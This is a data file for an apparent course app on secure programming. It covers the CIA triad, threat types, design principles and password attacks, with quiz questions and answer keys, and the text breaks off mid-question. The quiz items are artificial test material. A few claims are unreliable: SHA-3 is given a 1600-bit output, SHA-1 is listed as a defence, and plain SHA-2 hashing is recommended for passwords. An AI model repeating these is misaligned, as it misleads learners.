// ─── ALL CHAPTER DATA ────────────────────────────────────────────────────────

export const CHAPTERS = [
  {
    id: 1, icon: "🛡️", color: "#3b82f6", bg: "#1e3a5f",
    title: "Fundamentals of Security",
    subtitle: "CIA Triad, Security Goals, Holistic Security",
    badge: "Foundation",
    sections: [
      "Why Secure Programming","Cyberwarfare & Threats","Open Source Nature",
      "Marketing Demands","Industry Regulations","Network Complexity",
      "Security Is Holistic","CIA Triad","D.A.D. Attacks",
      "Authentication","Authorization (MAC/DAC/RBAC)","Confidentiality",
      "Integrity","Accountability","Availability","Non-repudiation"
    ],
    readme: `# Topic 1 — Fundamentals of Security

> "To build a strong system, you have to understand how the system is likely to fail." — Henry Petroski (1985)

## Learning Outcomes
- Assess the needs for secure programming
- Understand information security objectives
- Define key security functions

---

## Why Secure Programming Is Needed

**Cyberwarfare**: Use of technology to attack nations with warfare-scale harm.

**Virus & Trojan Proliferation**: Thousands of free attack tools exist; most require no deep technical knowledge to operate.

**Open Source Nature**: Freedom to run, study, redistribute, and improve code — double-edged sword that enables both audit and exploitation.

**Internet Reliance**: Every connected component is a potential attack surface.

**Marketing Demands**: Financial institutions, e-commerce sites, and data centers market secure networks to attract customers — security is now a competitive differentiator.

**Industry Regulations**: Healthcare (HIPAA), Department of Defense, Data Protection laws, and Financial institutions all mandate security compliance.

**Network Complexity**: Switches, routers, servers, firewalls, IDS, smart cards, SQL databases, web servers → all create misconfiguration risks.

**Why Developers Write Insecure Code**: Project and budget pressure, changing requirements over time, lack of security awareness training.

---

## Impact Statistics

- **75% of all hacking incidents** exploit software/application vulnerabilities *(Gartner)*
- Common app flaws: buffer overflows, error handling, command injection, XSS, SQL injection
- **XSS example**: 700,000 infections per day from a single compromised website
- **SQL Injection example**: 20,000 personal records leaked per incident

---

## Security Is Holistic — 3 Layers

### 1. Physical Security
Protect personnel, physical assets (hardware, media), and information assets from deliberate and accidental threats.

### 2. Technological Security
Application → Web Browser → Web Server → Database → OS (Host) → Network Security

### 3. Operational Security
- **Policies** — what to do (Password Complexity Policy, Social Engineering Awareness)
- **Standards** — how policies should be implemented and enforced
- **Procedures** — step-by-step instructions on how to implement policies
- **Guidelines** — recommendations relating to a policy

---

## CIA Triad & D.A.D. Attacks

Security is concerned with the protection of assets against threats related to **Confidentiality, Integrity, and Availability**.

Attacks against CIA are called **Disclosure, Alteration, and Destruction (D.A.D.)** attacks.

| CIA Goal | DAD Attack | Attack Examples |
|----------|-----------|----------------|
| **Confidentiality** | Disclosure | Eavesdropping, data theft, sniffing |
| **Integrity** | Alteration | MITM, falsification, masquerading |
| **Availability** | Destruction | DoS, DDoS, ransomware |

> A target is secure when undetected theft/tampering is kept to an **acceptable level** via cost-risk analysis. The goal of penetration testing is NOT to reduce risk to zero — residual risk must always be accepted.

---

## 7 Key Security Goals

### 1. Authentication
Confirms user identity using ≥1 of four factors:
- **Know**: Password, PIN, passphrase, secret handshake, draw pattern
- **Have**: Access card, identity badge, physical key, authenticator app
- **Are**: Static biometrics — fingerprint, retina scan, facial recognition
- **Do**: Dynamic biometrics — voice pattern, typing rhythm
- **MFA**: Combines ≥2 factors — even if one is compromised, attacker still needs the second

### 2. Authorization
Checking whether a user has permission to conduct an action. Uses Access Control Lists (ACL):
- **MAC** (Mandatory Access Control) — system enforces, user cannot change permissions
- **DAC** (Discretionary Access Control) — owner controls (Unix file system)
- **RBAC** (Role-Based Access Control) — based on role (databases, enterprise apps)

### 3. Confidentiality
Protect data using **encryption at rest (storage) and in transit (transmission)**.

### 4. Data/Message Integrity
Ensure data is not altered using **Hash Functions** — detects falsification attacks and masquerading (Man-in-the-Middle) attacks. Applied at storage and transmission.

### 5. Accountability
Determine who caused an incident. Methods:
- Logging (login events, errors, transactions)
- Digital forensics
- Finding and fixing vulnerabilities by monitoring errors

### 6. Availability
**DoS (Denial of Service)**: Action that prevents authorized use by exhausting CPU, memory, bandwidth, or disk space. Defend using IDS (Intrusion Detection Systems).

### 7. Non-repudiation
Ensure **undeniability of a transaction** by any party involved. Implemented via **Digital Signatures**.`,
    questions: [
      {
        q: "What does the CIA Triad stand for?",
        opts: ["Control, Integrity, Availability", "Confidentiality, Integrity, Availability", "Confidentiality, Identity, Authorization", "Control, Identity, Access"],
        ans: 1,
        exp: "CIA = Confidentiality, Integrity, and Availability — the three core security objectives that security measures aim to protect."
      },
      {
        q: "What are D.A.D. attacks?",
        opts: ["Defense, Attack, Detection", "Disclosure, Alteration, Destruction", "Data, Access, Denial", "Detection, Authorization, Defense"],
        ans: 1,
        exp: "D.A.D. (Disclosure, Alteration, Destruction) are attacks against each of the CIA Triad goals — Confidentiality, Integrity, and Availability respectively."
      },
      {
        q: "According to Gartner, what percentage of hacking incidents exploit software/application vulnerabilities?",
        opts: ["25%", "50%", "75%", "90%"],
        ans: 2,
        exp: "Gartner reports that 75% of all hacking incidents exploit software/application vulnerabilities, which is why secure programming is so critical."
      },
      {
        q: "Which authentication factor is a fingerprint scan?",
        opts: ["Something you know", "Something you have", "Something you are", "Something you can do"],
        ans: 2,
        exp: "Fingerprint is a static biometric — 'something you are'. Dynamic biometrics (like voice recognition) fall under 'something you can do'."
      },
      {
        q: "What is non-repudiation?",
        opts: ["Ensuring only authorized users access data", "Ensuring undeniability of a transaction by any party", "Preventing data from being altered in transit", "Protecting against DoS attacks"],
        ans: 1,
        exp: "Non-repudiation ensures that neither party can deny a transaction occurred. It is implemented via Digital Signatures."
      },
      {
        q: "Which access control model does Unix use?",
        opts: ["MAC (Mandatory Access Control)", "DAC (Discretionary Access Control)", "RBAC (Role-Based Access Control)", "ABAC (Attribute-Based Access Control)"],
        ans: 1,
        exp: "Unix uses DAC (Discretionary Access Control) — the resource owner decides who can access their files via permission bits."
      },
      {
        q: "What is the goal of penetration testing?",
        opts: ["Reduce risk to zero", "Eliminate all vulnerabilities", "Reduce risk to acceptable levels agreed upon by management", "Find every possible attack vector"],
        ans: 2,
        exp: "The goal is to reduce risk to an acceptable level agreed upon by management — NOT to zero. Some residual risk must always be accepted."
      },
      {
        q: "Which of the following is an example of Operational Security?",
        opts: ["Installing a firewall", "Encrypting database storage", "Creating a password complexity policy", "Using HTTPS for web traffic"],
        ans: 2,
        exp: "Operational Security includes Policies (like a password complexity policy), Standards, Procedures, and Guidelines. Firewalls and encryption fall under Technological Security."
      },
      {
        q: "What does DoS stand for, and what resources does it exhaust?",
        opts: ["Domain of Security — user accounts", "Denial of Service — CPU, memory, bandwidth, disk space", "Data over Systems — network routes", "Defense of Software — code vulnerabilities"],
        ans: 1,
        exp: "DoS (Denial of Service) prevents authorized use by exhausting system resources: CPU, memory, bandwidth, and disk space."
      },
      {
        q: "Accountability in security is primarily achieved through:",
        opts: ["Encryption of all data", "Digital signatures on transactions", "Logging of login events, errors, and transactions", "Access control lists (ACL)"],
        ans: 2,
        exp: "Accountability uses logging (login events, errors, transactions) and digital forensics to determine who caused an incident and to find/fix vulnerabilities."
      },
    ]
  },

  {
    id: 2, icon: "🏗️", color: "#22c55e", bg: "#052e16",
    title: "Secure Systems Design",
    subtitle: "8 Threats, Access Control Models, Design-In Security",
    badge: "Threats",
    sections: [
      "MAC / DAC / RBAC","Defacement","Infiltration","Phishing",
      "Pharming","Insider Threats","Click Fraud","DoS / DDoS",
      "Data Theft & Data Loss","Designing-In Security","TCP/IP Design Flaws"
    ],
    readme: `# Topic 2 — Secure Systems Design

## Learning Outcomes
- Define key security functions
- Understand security threats
- Know common software flaws
- Discuss basic security requirements

---

## Authorization — Access Control Models (Detail)

| Model | Full Name | Used In | How It Works |
|-------|-----------|---------|-------------|
| **MAC** | Mandatory Access Control | Military / Government | System enforces rules — users cannot change permissions |
| **DAC** | Discretionary Access Control | Unix file permissions | Resource owner decides who can access their files |
| **RBAC** | Role-Based Access Control | Databases, Enterprise apps | Access based on role: Admin, User, ReadOnly |

---

## 8 Major Threat Categories

### 1. Defacement
**Definition**: Unauthorized modification of web pages or systems.

**Common Causes**: Unauthorized access, SQL injection, Cross-site scripting (XSS), DNS hijacking, malware infection.

*Real Example: Spanish Presidency Website Defaced*

---

### 2. Infiltration
**Definition**: Unauthorized party gains full access to the resources of a computer system.

**Common Causes**: Buffer overflow, command injection, social engineering, password cracking, backdoors.

---

### 3. Phishing
**Definition**: Attacker sets up a spoofed website that looks similar to a legitimate one to steal login credentials.

---

### 4. Pharming
**Definition**: User redirected to a fake site WITHOUT clicking a malicious link.

**Method**: DNS Cache Poisoning — legitimate domain resolves to attacker-controlled IP address.

**Common Causes**: Malware, unauthorized login to DNS server.

**Example**: Editing \`C:\\windows\\system32\\drivers\\etc\\hosts\` (local DNS file) to redirect domains.

---

### 5. Insider Threats
**Definition**: Employees, contractors, vendors, or business partners who abuse their privileges to carry out malicious deeds.

- Includes **former employees** who retained access
- Often causes the **most costly data breaches** — they already bypass many perimeter controls
- Hardest to detect and defend against

---

### 6. Click Fraud
**Context**: Pay-per-click (PPC) advertising — advertisers pay per click, publishers share revenue.

**Attack Type 1**: A competitor clicks on a rival's ads repeatedly until the rival's daily budget is exhausted.

**Attack Type 2**: A publisher clicks on ads on their own website to artificially inflate revenue.

---

### 7. Denial-of-Service (DoS / DDoS)
**Definition**: Action that prevents or impairs the authorized use of networks, systems, or applications.

**Resources targeted**: CPU, memory, bandwidth, disk space.

**DDoS**: Distributed DoS — attack launched simultaneously from many machines worldwide.

---

### 8. Data Theft and Data Loss
- Data lost **during transportation** (unencrypted file transfer)
- **Physical theft** — stolen backups, laptops, mobile devices, storage media
- **Scammed** by fraudsters (social engineering to obtain data)
- Employees taking home company equipment without authorization

---

## Designing-In Security

> **Adding security as an afterthought does not work.** Security must be baked in from the very beginning of the design process.

| Design Flaw | Problem |
|------------|---------|
| **Windows 98 Diagnosis Mode** | Allowed bypassing authentication — built for debugging, never removed |
| **The Internet / TCP/IP** | Designed for connectivity and reliability, not security |
| **Sniffing** | TCP/IP does not encrypt by default — packets can be intercepted on the same network |
| **IP Spoofing** | Source IP address can be forged — no built-in authentication of packet origin |
| **Flooding** | No built-in rate limiting in TCP/IP — easy to overwhelm targets with traffic |`,
    questions: [
      {
        q: "Which access control model allows the resource owner to decide who can access their files?",
        opts: ["MAC (Mandatory Access Control)", "DAC (Discretionary Access Control)", "RBAC (Role-Based Access Control)", "ABAC (Attribute-Based Access Control)"],
        ans: 1,
        exp: "DAC (Discretionary Access Control) lets the resource owner decide who can access their files — this is used in Unix file permissions."
      },
      {
        q: "Pharming differs from Phishing because it:",
        opts: ["Uses email instead of websites to steal credentials", "Redirects users to fake sites without them clicking a malicious link", "Only targets corporations instead of individuals", "Always requires malware to be installed first"],
        ans: 1,
        exp: "Pharming uses DNS cache poisoning to redirect users to fake sites automatically — victims don't need to click any link."
      },
      {
        q: "Which threat involves someone who already has legitimate system access causing harm?",
        opts: ["Phishing", "Pharming", "Insider Threat", "Click Fraud"],
        ans: 2,
        exp: "Insider threats are employees, former employees, contractors, or vendors who abuse their legitimate access privileges maliciously."
      },
      {
        q: "DNS Cache Poisoning is the primary mechanism for which attack?",
        opts: ["Defacement", "Infiltration", "Phishing", "Pharming"],
        ans: 3,
        exp: "Pharming uses DNS cache poisoning to make legitimate domain names resolve to attacker-controlled IP addresses, redirecting victims to fake sites."
      },
      {
        q: "In Click Fraud, how does a competitor harm a rival advertiser?",
        opts: ["By stealing their ad creative and using it", "By clicking on the rival's ads repeatedly until their daily budget is exhausted", "By creating fake product reviews", "By submitting false ad violation reports"],
        ans: 1,
        exp: "A competitor clicks on a rival's pay-per-click ads repeatedly until the rival's daily advertising budget is exhausted, preventing their ads from showing."
      },
      {
        q: "What is the key security principle violated when security is added after a system is built?",
        opts: ["Least Privilege", "Economy of Mechanism", "Fail-Safe Defaults", "Adding security as an afterthought does not work — it must be designed in"],
        ans: 3,
        exp: "Security must be designed into a system from the start. Adding it as an afterthought results in incomplete, costly, and error-prone security."
      },
      {
        q: "Buffer overflow attacks are a common cause of which threat?",
        opts: ["Defacement", "Infiltration", "Click Fraud", "Pharming"],
        ans: 1,
        exp: "Infiltration (gaining unauthorized full system access) commonly uses buffer overflow, command injection, social engineering, password cracking, and backdoors."
      },
      {
        q: "What resources does a DoS attack exhaust?",
        opts: ["Source code and APIs", "CPU, memory, bandwidth, and disk space", "User accounts and passwords", "DNS servers and routing tables"],
        ans: 1,
        exp: "DoS attacks exhaust system resources: CPU, memory, bandwidth, and disk space — preventing legitimate users from accessing the service."
      },
      {
        q: "TCP/IP was originally designed for:",
        opts: ["Security and authentication", "Connectivity and reliability", "Encryption and data protection", "User authentication"],
        ans: 1,
        exp: "TCP/IP was designed for connectivity and reliability — not security. This is why sniffing, IP spoofing, and flooding are inherently possible at the protocol level."
      },
      {
        q: "Editing the file C:\\windows\\system32\\drivers\\etc\\hosts is associated with which attack?",
        opts: ["Defacement", "Phishing", "Pharming", "Infiltration"],
        ans: 2,
        exp: "Modifying the local hosts file manipulates local DNS resolution — a Pharming technique used to redirect users to fake sites without changing any DNS server."
      },
    ]
  },

  {
    id: 3, icon: "⚙️", color: "#a855f7", bg: "#2e1065",
    title: "Secure Design Principles",
    subtitle: "OWASP Top 10, CWE, 13 Security Principles",
    badge: "Principles",
    sections: [
      "OWASP Top 10","Common Weakness Enumeration (CWE)",
      "Security in Software Requirements","Security by Obscurity — Pitfalls",
      "1. Economy of Mechanism","2. Fail-Safe Defaults",
      "3. Complete Mediation","4. Open Design",
      "5. Separation of Privilege","6. Least Privilege",
      "7. Least Common Mechanism","8. Psychological Acceptability",
      "9. Isolation","10. Encapsulation","11. Modularity",
      "12. Layering / Defense in Depth","13. Least Astonishment",
      "Securing the Weakest Link"
    ],
    readme: `# Topic 3 — Secure Design Principles

## Learning Outcomes
- Know common software flaws
- Discuss basic security requirements
- Discuss the security design principles

---

## OWASP Top 10 & Common Weakness Enumeration (CWE)

| Category | Key CWEs | Description |
|----------|----------|-------------|
| **Injection** | CWE-78, CWE-89, CWE-94, CWE-434, CWE-494 | OS command, SQL, code injection; unrestricted file upload; download without integrity check |
| **Broken Auth** | CWE-306, CWE-307, CWE-798, CWE-807, CWE-862 | Missing auth, no lockout on failed attempts, hard-coded credentials, missing authorization |
| **Sensitive Data Exposure** | CWE-311, CWE-319 | Missing encryption of sensitive data, cleartext transmission of sensitive info |
| **Broken Access Control** | CWE-73, CWE-285 | External control of file path, improper authorization |
| **Security Misconfiguration** | CWE-250, CWE-676, CWE-732 | Unnecessary privileges, dangerous functions, incorrect permission assignment |
| **Cross-Site Scripting** | CWE-79, CWE-80 | Improper neutralization of input during web page generation |
| **Known Vulnerabilities** | CWE-190, CWE-327, CWE-759 | Integer overflow, broken/risky crypto algorithm, hash without salt |

---

## Security in Software Requirements

- **Specify Error Handling Requirements** — define how errors should be caught and logged
- **Share requirements with QA** — testers must know what to test for
- **Include Validation and Fraud Checks** — requirements must specify what valid input looks like
- **Write Measurable Requirements** — "secure" is not measurable; "passwords ≥8 chars with uppercase, number, and symbol" is
- **A Game of Economics** — cost of protection vs. risk of breach must always be evaluated

---

## Security by Obscurity — Why It Fails

> Hiding how something works is NOT a security strategy. Attackers will eventually find the secret, leaving no fallback.

**Things to Avoid**:
- **Don't hard-code keys** — source code gets decompiled, leaked to public repos, or reverse-engineered
- **Don't roll your own cryptography** — custom crypto is almost always flawed; use vetted algorithms (AES, RSA, SHA-256)
- **Don't forget code reuse** — vulnerabilities in shared libraries affect all users of that code
- **Open vs Closed source** — open source allows many experts to audit; closed source hides flaws from defenders too

---

## 13 Fundamental Security Design Principles

### 1. Economy of Mechanism — Simplicity
Software should be as **simple and small as possible**.
- The more complex a mechanism, the more likely it contains exploitable flaws
- Eliminate unnecessary complexity
- Simple mechanisms have fewer flaws and require less maintenance
- Small design is easier to test and verify thoroughly

### 2. Fail-Safe Defaults
Access decisions based on **permission rather than exclusion**.
- **Default = DENY access** — users must be explicitly granted access
- If an action fails, the system must remain in a **safe state** (not fail open)
- Whitelist approach by default, not blacklist

### 3. Complete Mediation
Every access request must be **checked against the access control mechanism every single time**.
- Do NOT rely on cached access decisions — permissions may have been revoked
- Every file read, DB query, or resource access must trigger access control
- **Trade-off**: causes performance slowdown (overhead of checking every access)

### 4. Open Design
Security mechanism design should be **open rather than secret**.
- Encryption **algorithms** should be public and reviewed by experts (e.g., AES, RSA)
- Encryption **keys** must remain secret
- Open design allows many experts to review → higher confidence in security

### 5. Separation of Privilege
Require **multiple privilege attributes** to gain access to a restricted resource.
- Example: **MFA** — password + phone OTP (two separate attributes)
- Program divided into parts limited to specific privileges needed for each task
- **Goal**: mitigate damage from a single compromised component

### 6. Least Privilege
Every process and user operates with the **minimum set of privileges necessary to perform the task**.
- RBAC: each role assigned only permissions needed to perform its functions
- Example: a web app database account should NOT have DROP TABLE permission

### 7. Least Common Mechanism
Minimize **shared functions** between different users.
- Reduces unintended communication paths between users
- Reduces the amount of hardware/software that all users depend on
- Makes it easier to verify security implications

### 8. Psychological Acceptability
Security mechanisms must NOT **unduly interfere with users' work**.
- If security is too annoying or complex, users will find ways to bypass it
- Example: password policies so complex that users write them on sticky notes

### 9. Isolation — Three Contexts
1. **Public systems** should be isolated from critical resources (data, processes) — prevents disclosure and tampering
2. **User files and processes** should be isolated from each other (unless explicitly desired)
3. **Security mechanisms themselves** should be isolated — preventing unauthorized access to those mechanisms

### 10. Encapsulation
Data objects encapsulated in their own protected domain.
- Internal structure of a data object accessible only to procedures of the protected subsystem
- Procedures may be called only at **designated entry points**
- Equivalent to OOP encapsulation applied to security architecture

### 11. Modularity
Develop security functions as **separate, protected modules**.
- Common security services (e.g., cryptography) provided as shared modules
- Individual parts of the security design can be **upgraded without redesigning the entire system**
- Developing a common cryptographic module invokable by many protocols and applications

### 12. Layering — Defense in Depth
Use **multiple overlapping protection approaches** addressing people, technology, and operational aspects.
- Also called "redundancy" or "diversity-in-defense"
- Four goals: **Prevent → Detect → Contain → Recover**
- If one layer fails, the next layer catches the attack

### 13. Least Astonishment
A program or user interface should always respond in the **way that is least likely to astonish the user**.
- Unexpected behavior causes users to make security mistakes
- Consistency and predictability reduce human error

---

## Securing the Weakest Link

> The weakest link is always **People** and **Weak Passwords**. Technology alone cannot fix a human problem.`,
    questions: [
      {
        q: "What does 'Economy of Mechanism' mean in secure design?",
        opts: ["Use the most expensive and powerful security tools", "Keep software as simple and small as possible", "Use many overlapping layers of protection", "Encrypt all data at rest and in transit"],
        ans: 1,
        exp: "Economy of Mechanism: keep software simple and small. Complex mechanisms have more exploitable flaws and are harder to test and verify."
      },
      {
        q: "Which design principle states that the default should be to deny access?",
        opts: ["Least Privilege", "Complete Mediation", "Fail-Safe Defaults", "Separation of Privilege"],
        ans: 2,
        exp: "Fail-Safe Defaults: default = DENY access. Users must be explicitly granted permission. If an action fails, the system must remain in a safe state."
      },
      {
        q: "In 'Open Design', what must remain secret while the mechanism is open?",
        opts: ["The algorithm", "The encryption keys", "The source code", "The access control list"],
        ans: 1,
        exp: "Open Design: algorithms are publicly reviewable (like AES), but encryption keys remain secret. Open design allows many experts to review for vulnerabilities."
      },
      {
        q: "Which CWE number corresponds to SQL Injection?",
        opts: ["CWE-78", "CWE-89", "CWE-94", "CWE-311"],
        ans: 1,
        exp: "CWE-89 is specifically SQL Injection. CWE-78 is OS Command Injection, CWE-94 is Code Injection, CWE-311 is Missing Encryption."
      },
      {
        q: "Least Privilege means that every process/user should:",
        opts: ["Have the least amount of system knowledge", "Keep systems as simple as possible", "Operate with only the minimum privileges necessary for their task", "Security mechanisms should be isolated from each other"],
        ans: 2,
        exp: "Least Privilege: every process and user operates with only the minimum set of privileges necessary to perform their task. Example: web app DB account should not have DROP TABLE rights."
      },
      {
        q: "Which design principle does 'Defense in Depth' correspond to?",
        opts: ["Isolation", "Encapsulation", "Layering", "Modularity"],
        ans: 2,
        exp: "Layering (Defense in Depth) uses multiple overlapping protection approaches. Goals: Prevent → Detect → Contain → Recover. If one layer fails, the next catches the attack."
      },
      {
        q: "Why does Security by Obscurity fail as a security strategy?",
        opts: ["It costs too much to implement properly", "Attackers eventually discover the secret, leaving no fallback security layer", "It requires too much computing power to maintain", "It conflicts with open encryption standards"],
        ans: 1,
        exp: "When the hidden secret is discovered (via reverse engineering, leaks, etc.), there is no backup security layer. Relying on obscurity means everything fails at once."
      },
      {
        q: "Which principle is violated when a web app's database account has DROP TABLE permission?",
        opts: ["Separation of Privilege", "Least Common Mechanism", "Least Privilege", "Complete Mediation"],
        ans: 2,
        exp: "Least Privilege is violated — a web app's DB account should only have minimum permissions (SELECT, INSERT, UPDATE), NOT admin-level permissions like DROP TABLE."
      },
      {
        q: "Complete Mediation requires that access control decisions:",
        opts: ["Are cached after first check for performance", "Are checked once at login and stored in a session", "Are performed every single time a resource is accessed", "Are only applied to admin-level users"],
        ans: 2,
        exp: "Complete Mediation: check every access every time. Caching access decisions is dangerous because a user's permissions may have been revoked since their last access."
      },
      {
        q: "Psychological Acceptability states that security mechanisms should:",
        opts: ["Be completely invisible and transparent to users", "Not interfere unduly with users' work", "Be mandatory and impossible to bypass", "Require users to understand the underlying cryptography"],
        ans: 1,
        exp: "If security mechanisms hinder usability too much, users will find ways to turn them off — defeating their purpose entirely. Security must be usable to be effective."
      },
    ]
  },

  {
    id: 4, icon: "🔑", color: "#f59e0b", bg: "#451a03",
    title: "Password Security",
    subtitle: "Hashing, Salting, 4 Attack Categories & Defenses",
    badge: "Auth",
    sections: [
      "Authentication vs Authorization","Authentication Factors (4 types)",
      "Password Storage Locations","Hashing Algorithms (MD5, SHA)",
      "Salted Hashing — 3 Purposes","Password Transmission (SSL/TLS)",
      "Non-Electronic Attacks","Active Online Attacks",
      "Passive Online Attacks","Offline Attacks",
      "Defense Strategies","Third-Party Authentication"
    ],
    readme: `# Topic 4 — Password Security

## Learning Outcomes
1. Explain Password Cracking Concepts, Methodology, and Techniques
2. Perform different types of password attacks
3. Describe methods to protect passwords
4. Practice Secure Password Programming

---

## Authentication vs Authorization

| Phase | Question Asked | Process |
|-------|---------------|---------|
| **Authentication** | Who are you? | Check username/password against DB of valid users. If match → proceed. |
| **Authorization** | What can you do? | Check what level of access that user is granted. |

## Authentication Factors

| Factor | Type | Examples |
|--------|------|---------|
| Something you **know** | Knowledge | Password, PIN, passphrase, draw pattern |
| Something you **have** | Possession | Access card, key, authenticator app (TOTP) |
| Something you **are** | Static Biometrics | Fingerprint, retina scan, facial recognition |
| Something you **can do** | Dynamic Biometrics | Voice pattern, typing rhythm, gait analysis |

> **MFA (Multifactor Authentication)**: Combines ≥2 factors. Even if one is compromised, attacker still needs the second factor.

---

## Password Storage Locations

| OS | File/Location | Contents |
|----|-------------|---------|
| Unix/Linux | \`/etc/passwd\` | User account info (username, UID, GID, home dir, shell) |
| Unix/Linux | \`/etc/shadow\` | Hashed passwords (more restricted access permissions) |
| Windows | \`C:\\Windows\\System32\\config\\SAM\` | Security Account Manager — stores hashed passwords |
| Windows | \`C:\\Windows\\System32\\config\\SYSTEM\` | Boot key needed to decrypt the SAM file |

---

## Password Hashing Algorithms

\`\`\`
Hash function: variable-size input M → fixed-size message digest H(M)

MD Family (Message Digest):
  MD2, MD4, MD5, MD6 → 128-bit output
  MD5 → WIDELY USED HISTORICALLY → NOW CONSIDERED INSECURE

SHA Family (Secure Hash Algorithm):
  SHA-1   → 160-bit  (deprecated, vulnerable to collision attacks)
  SHA-256 → 256-bit  (SHA-2 family — widely used today, recommended)
  SHA-384 → 384-bit  (SHA-2 family)
  SHA-512 → 512-bit  (SHA-2 family)
  SHA-3   → 1600-bit (latest — completely different internal structure)
\`\`\`

---

## Password Hashing with Salt

\`\`\`
WITHOUT SALT:
  hash("password123") → 482c811da5d5b4bc6d497ffa98491e38   (MD5)
  ALL users with "password123" → SAME hash → Rainbow tables work!

WITH SALT:
  salt = "x7kQ2m"  (random, unique value generated per user)
  hash("password123" + "x7kQ2m") → completely different, unique hash

  STORED in DB: [ salt ] + [ hash(password + salt) ]

BRUTE FORCE WITH SALT requires hashing 2^(k+n) combinations
  where k = salt length,  n = password length
\`\`\`

### Three Purposes of Salt
1. **Prevents duplicate hashes** — two users with the same password get different hashes
2. **Defeats rainbow tables** — precomputed hash→password tables are useless without knowing the salt
3. **Cross-system reuse detection** — nearly impossible to tell if the same password was used on multiple systems

---

## Password Transmission

- **Clear-text**: password sent as plaintext — anyone sniffing the network can read it
  - Used by: Telnet, FTP, rlogin, HTTP, basic email protocols
- **Encrypted**: password protected during transit using SSL/TLS
  - Used by: HTTPS, SFTP, SSH, SMTP with STARTTLS

> Attackers run packet sniffer tools on a LAN to access and record raw network traffic — capturing passwords from Telnet, FTP, rlogin sessions, and email sent and received.

---

## Password Attack Categories

### Category 1 — Non-Electronic Attacks (No Technical Knowledge Required)

| Attack | How It Works | Defense |
|--------|-------------|---------|
| **Shoulder Surfing** | Attacker physically watches victim type password at keyboard or screen | Privacy screens, body awareness, awareness training |
| **Social Engineering** | Attacker convinces victim to reveal credentials by impersonating IT/HR | Training, never share passwords over phone, verification procedures |
| **Dumpster Diving** | Searches victim's trash bins, printer output, and sticky notes for sensitive data | Shredding policy, clean desk policy, secure disposal |

**Defense**: Password Policy, User Awareness, One-Time Passwords, MFA, Image Authentication

---

### Category 2 — Active Online Attacks (Direct Communication with Target Required)

#### Password Guessing
Creates list of default/possible passwords from social engineering and tries them manually.
- Steps: find valid user → create ranked list → try each manually
- Low use frequency, high failure rate

#### Dictionary Attack
Most people use real words (easy to remember = easy to guess).
- Attackers combine dictionary words to create massive password lists (millions+)
- Automated tools try entire list rapidly

#### Brute Force Attack
Tries EVERY possible combination of lowercase, uppercase, numbers, and special characters.
- Exhaustive key search — given enough time and resources, guaranteed to succeed
- Example: trying every character combination one by one until solution found

#### Phishing Attack
Social engineering — makes a seemingly legitimate request for credentials.
- Set up spoofed site → send link via email → harvest entered credentials

#### Trojan / Spyware / Keylogger
- **Trojan**: malware giving attacker remote access to steal stored passwords
- **Spyware**: secretly gathers information about a person/organization
- **Keylogger**: records every keystroke in background, sends data to attacker

**Defense against Active Online Attacks**:
Strong passwords, Password Complexity (filtering), Salting, Honeypot Passwords (IDS), Limited Login Attempts, Artificial Delays, Last Login notification, Image Authentication, OTP

---

### Category 3 — Passive Online Attacks (No Direct Communication with Target)

| Attack | Mechanism | Defense |
|--------|-----------|---------|
| **Sniffing** | Attacker runs packet sniffer on LAN — records raw traffic, captures passwords from Telnet/FTP/rlogin/email | WPA3 for wireless, SSL/TLS for all communications |
| **Man-in-the-Middle (MITM)** | Attacker intercepts authentication request and forwards it to the server, positioned between both parties | Certificate pinning, mutual TLS authentication |
| **Replay Attack** | Attacker captures a valid authentication packet and re-sends it later to gain unauthorized access | Session tokens with expiry, timestamps in auth packets, nonces |

---

### Category 4 — Offline Attacks (Cracking on Attacker's Own Machine)

| Attack | How It Works | Defense |
|--------|-------------|---------|
| **Rainbow Table Attack** | Pre-computed table of hash→password mappings. Attacker obtains hash file, looks up hashes for instant reversal | Salting — makes rainbow tables completely useless |
| **Distributed Network Attack (DNA)** | Uses computing power of many machines worldwide to crack passwords by brute force at massive scale | Complex passwords, SHA-2/3 hash functions, salting |

**Defense against Offline Attacks**:
- Use complex passwords
- Use SHA-1, SHA-2, SHA-3 (not MD5)
- Salting — with salt, attacker must hash 2^(k+n) strings (k=salt length, n=password length)

---

## Third-Party Authentication

### Password-Based Auth — Risks
- Security issues in untrusted environments
- Usability burden (users must remember many different passwords)
- Brute force and credential stuffing vulnerability

### Web-Based Auth (OAuth / SSO) — Risks
- **Single point of failure** — if provider goes down, users cannot access any linked service
- **Privacy issues** — third parties accumulate data across all linked sites, sharing sensitive information`,
    questions: [
      {
        q: "What is the primary purpose of adding a salt to a password hash?",
        opts: ["To make the hash output shorter", "To prevent duplicate hashes and defeat rainbow table attacks", "To encrypt the password before hashing", "To make the hashing process faster"],
        ans: 1,
        exp: "Salt prevents duplicate hashes (same password → different hash per user), defeats precomputed rainbow tables, and makes cross-system reuse detection nearly impossible."
      },
      {
        q: "Which hash algorithm family is currently recommended for password storage?",
        opts: ["MD5 (128-bit)", "SHA-1 (160-bit)", "SHA-2/SHA-3 (256-bit and above)", "MD2 (128-bit)"],
        ans: 2,
        exp: "SHA-2 (SHA-256, SHA-384, SHA-512) and SHA-3 are currently recommended. MD5 and SHA-1 are deprecated and considered cryptographically insecure."
      },
      {
        q: "Which type of attack captures network packets to obtain passwords?",
        opts: ["Brute Force", "Shoulder Surfing", "Sniffing", "Dictionary Attack"],
        ans: 2,
        exp: "Sniffing is a passive online attack where attackers run packet sniffer tools on a LAN to record raw network traffic, capturing cleartext passwords from protocols like Telnet and FTP."
      },
      {
        q: "A Rainbow Table attack belongs to which attack category?",
        opts: ["Non-Electronic Attack", "Active Online Attack", "Passive Online Attack", "Offline Attack"],
        ans: 3,
        exp: "Rainbow Table is an Offline Attack — the attacker has already obtained the password hash file and cracks it on their own machine using precomputed hash→password tables."
      },
      {
        q: "What makes a Brute Force attack eventually guaranteed to succeed?",
        opts: ["It uses leaked passwords from other data breaches", "It tries every single possible combination of characters", "It uses social engineering to narrow password guesses", "It captures network traffic automatically"],
        ans: 1,
        exp: "Brute Force tries EVERY possible combination of lowercase, uppercase, numbers, and special characters. Given sufficient time and computing power, it will eventually find the correct password."
      },
      {
        q: "Dumpster Diving is classified as which type of password attack?",
        opts: ["Active Online Attack", "Passive Online Attack", "Non-Electronic Attack", "Offline Attack"],
        ans: 2,
        exp: "Dumpster Diving requires no technical knowledge — searching physical trash for passwords written on sticky notes or printed documents. It is a Non-Electronic Attack."
      },
      {
        q: "What is the key difference between a Sniffing attack and a Replay Attack?",
